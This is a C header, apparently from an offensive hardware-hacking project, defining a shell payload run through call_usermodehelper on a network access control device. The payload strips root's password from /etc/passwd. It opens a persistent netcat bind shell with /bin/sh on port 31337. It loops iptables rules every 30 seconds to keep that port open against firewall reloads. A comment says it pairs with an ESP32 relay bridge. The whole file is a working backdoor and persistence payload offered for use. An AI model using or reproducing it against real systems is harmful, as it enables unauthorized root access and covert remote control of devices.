#pragma once
/*
 * NAC_CMD — shell command executed via call_usermodehelper on the target.
 *
 * Does two things in one shot:
 *   1. Passwordless root: removes the 'x' from root's password field in
 *      /etc/passwd so login via UART console requires no password.
 *      sed is idempotent — safe to run if already applied.
 *   2. Relay bridge: opens a persistent nc listener on :31337 with /bin/sh;
 *      the iptables loop re-inserts allow rules every 30 s in case the NAC
 *      firewall reloads them.  Used together with nac-ws-bridge (esp32s3).
 */
#define NAC_CMD \
    "sed -i 's/^root:x:/root::/' /etc/passwd;" \
    "P=31337;nc -llp$P -e/bin/sh&" \
    "while :;do " \
    "iptables -I INPUT -p tcp --dport $P -j ACCEPT;" \
    "iptables -I OUTPUT -p tcp --sport $P -j ACCEPT;" \
    "sleep 30;done&"
